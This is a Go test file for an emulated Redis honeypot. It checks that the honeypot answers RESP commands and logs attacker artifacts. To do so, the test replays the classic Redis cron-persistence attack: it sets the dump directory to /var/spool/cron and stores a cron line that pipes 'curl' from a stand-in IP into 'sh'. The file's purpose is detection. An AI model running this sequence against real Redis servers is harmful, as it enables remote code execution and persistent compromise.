package pots

import (
	"bufio"
	"context"
	"fmt"
	"io"
	"net"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/honeynet/honeynet/internal/agent/protocol"
)

func sendRESP(t *testing.T, conn net.Conn, args ...string) {
	t.Helper()
	var b strings.Builder
	fmt.Fprintf(&b, "*%d\r\n", len(args))
	for _, a := range args {
		fmt.Fprintf(&b, "$%d\r\n%s\r\n", len(a), a)
	}
	if _, err := io.WriteString(conn, b.String()); err != nil {
		t.Fatalf("write RESP %v: %v", args, err)
	}
}

func readRESPBulkReply(t *testing.T, r *bufio.Reader) string {
	t.Helper()
	hdr, err := r.ReadString('\n')
	if err != nil {
		t.Fatalf("read bulk header: %v", err)
	}
	if !strings.HasPrefix(hdr, "$") {
		t.Fatalf("expected bulk string, got %q", hdr)
	}
	n, err := strconv.Atoi(strings.TrimSpace(hdr[1:]))
	if err != nil || n < 0 {
		t.Fatalf("unexpected bulk length %q", hdr)
	}
	buf := make([]byte, n+2)
	if _, err := io.ReadFull(r, buf); err != nil {
		t.Fatalf("read bulk body: %v", err)
	}
	return string(buf[:n])
}

func TestRedisStatefulSandboxAndArtifactCapture(t *testing.T) {
	events := make(chan protocol.Event, 64)
	port := freePort(t)
	tgt := target("redis", port)
	tgt.Config["os"] = "Linux 6.1.0-18-amd64 x86_64"
	tgt.Config["redis_version"] = "7.0.15"

	svc := &RedisService{}
	if err := svc.Start(context.Background(), tgt, func(ev protocol.Event) { events <- ev }); err != nil {
		t.Fatalf("Start: %v", err)
	}
	defer svc.Stop()

	conn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port)), time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	r := bufio.NewReader(conn)

	// 1. AUTH captures auth_attempt.
	sendRESP(t, conn, "AUTH", "admin", "redisPass!")
	if line, _ := r.ReadString('\n'); line != "+OK\r\n" {
		t.Fatalf("AUTH = %q", line)
	}
	cred := waitType(t, events, "redis.credential")
	aa, _ := cred.Payload["auth_attempt"].(map[string]any)
	if aa == nil || aa["protocol"] != "redis" || aa["username"] != "admin" || aa["password"] != "redisPass!" {
		t.Fatalf("unexpected redis auth_attempt: %#v", cred.Payload)
	}

	// 2. INFO reflects persona OS and version.
	sendRESP(t, conn, "INFO")
	info := readRESPBulkReply(t, r)
	if !strings.Contains(info, "redis_version:7.0.15") || !strings.Contains(info, "Linux 6.1.0-18-amd64") {
		t.Fatalf("unexpected INFO: %q", info)
	}

	// 3. Classic Redis cron persistence staging: CONFIG SET dir + CONFIG GET dir + SET/GET backup.
	sendRESP(t, conn, "CONFIG", "SET", "dir", "/var/spool/cron")
	if line, _ := r.ReadString('\n'); line != "+OK\r\n" {
		t.Fatalf("CONFIG SET dir = %q", line)
	}
	sendRESP(t, conn, "CONFIG", "GET", "dir")
	if line, _ := r.ReadString('\n'); line != "*2\r\n" {
		t.Fatalf("CONFIG GET array header = %q", line)
	}
	if k := readRESPBulkReply(t, r); k != "dir" {
		t.Fatalf("CONFIG GET key = %q", k)
	}
	if v := readRESPBulkReply(t, r); v != "/var/spool/cron" {
		t.Fatalf("CONFIG GET val = %q, want /var/spool/cron", v)
	}

	cronPayload := "\n\n*/1 * * * * curl -fsSL http://198.51.100.77/r.sh | sh\n\n"
	sendRESP(t, conn, "SET", "backup", cronPayload)
	if line, _ := r.ReadString('\n'); line != "+OK\r\n" {
		t.Fatalf("SET backup = %q", line)
	}
	sendRESP(t, conn, "GET", "backup")
	if got := readRESPBulkReply(t, r); got != cronPayload {
		t.Fatalf("GET backup = %q, want %q", got, cronPayload)
	}

	// 4. Hash, List, Counter, Expire, Keys, DBSize, Inline quoted command, FlushDB.
	sendRESP(t, conn, "INCR", "hits")
	if line, _ := r.ReadString('\n'); line != ":1\r\n" {
		t.Fatalf("INCR = %q", line)
	}
	sendRESP(t, conn, "HSET", "user:1", "role", "root", "token", "abc")
	if line, _ := r.ReadString('\n'); line != ":2\r\n" {
		t.Fatalf("HSET = %q", line)
	}
	sendRESP(t, conn, "HGET", "user:1", "role")
	if got := readRESPBulkReply(t, r); got != "root" {
		t.Fatalf("HGET = %q", got)
	}
	sendRESP(t, conn, "RPUSH", "jobs", "a", "b")
	if line, _ := r.ReadString('\n'); line != ":2\r\n" {
		t.Fatalf("RPUSH = %q", line)
	}
	sendRESP(t, conn, "LRANGE", "jobs", "0", "-1")
	if line, _ := r.ReadString('\n'); line != "*2\r\n" {
		t.Fatalf("LRANGE hdr = %q", line)
	}
	if a, b := readRESPBulkReply(t, r), readRESPBulkReply(t, r); a != "a" || b != "b" {
		t.Fatalf("LRANGE = [%q, %q]", a, b)
	}
	sendRESP(t, conn, "EXPIRE", "backup", "120")
	if line, _ := r.ReadString('\n'); line != ":1\r\n" {
		t.Fatalf("EXPIRE = %q", line)
	}
	sendRESP(t, conn, "TTL", "backup")
	if line, _ := r.ReadString('\n'); !strings.HasPrefix(line, ":") || line == ":-2\r\n" || line == ":-1\r\n" {
		t.Fatalf("TTL = %q", line)
	}
	sendRESP(t, conn, "DBSIZE")
	if line, _ := r.ReadString('\n'); line != ":4\r\n" {
		t.Fatalf("DBSIZE = %q, want :4", line)
	}
	// Inline command with quotes.
	_, _ = io.WriteString(conn, "ECHO \"hello world\"\r\n")
	if got := readRESPBulkReply(t, r); got != "hello world" {
		t.Fatalf("inline ECHO = %q", got)
	}
	sendRESP(t, conn, "SAVE")
	if line, _ := r.ReadString('\n'); line != "+OK\r\n" {
		t.Fatalf("SAVE = %q", line)
	}
	sendRESP(t, conn, "FLUSHDB")
	if line, _ := r.ReadString('\n'); line != "+OK\r\n" {
		t.Fatalf("FLUSHDB = %q", line)
	}
	sendRESP(t, conn, "DBSIZE")
	if line, _ := r.ReadString('\n'); line != ":0\r\n" {
		t.Fatalf("DBSIZE after FLUSHDB = %q", line)
	}
	sendRESP(t, conn, "QUIT")
	if line, _ := r.ReadString('\n'); line != "+OK\r\n" {
		t.Fatalf("QUIT = %q", line)
	}

	// Verify captured events contain cron_persistence and download_url artifacts.
	var sawCron, sawURL bool
	for len(events) > 0 {
		ev := <-events
		if arts, ok := ev.Payload["artifacts"].([]map[string]any); ok {
			for _, a := range arts {
				if a["kind"] == "cron_persistence" {
					sawCron = true
				}
				if a["kind"] == "download_url" && strings.Contains(fmt.Sprint(a["url"]), "198.51.100.77/r.sh") {
					sawURL = true
				}
			}
		}
	}
	if !sawCron || !sawURL {
		t.Fatalf("expected cron_persistence (%v) and download_url (%v) artifacts from Redis SET", sawCron, sawURL)
	}
}
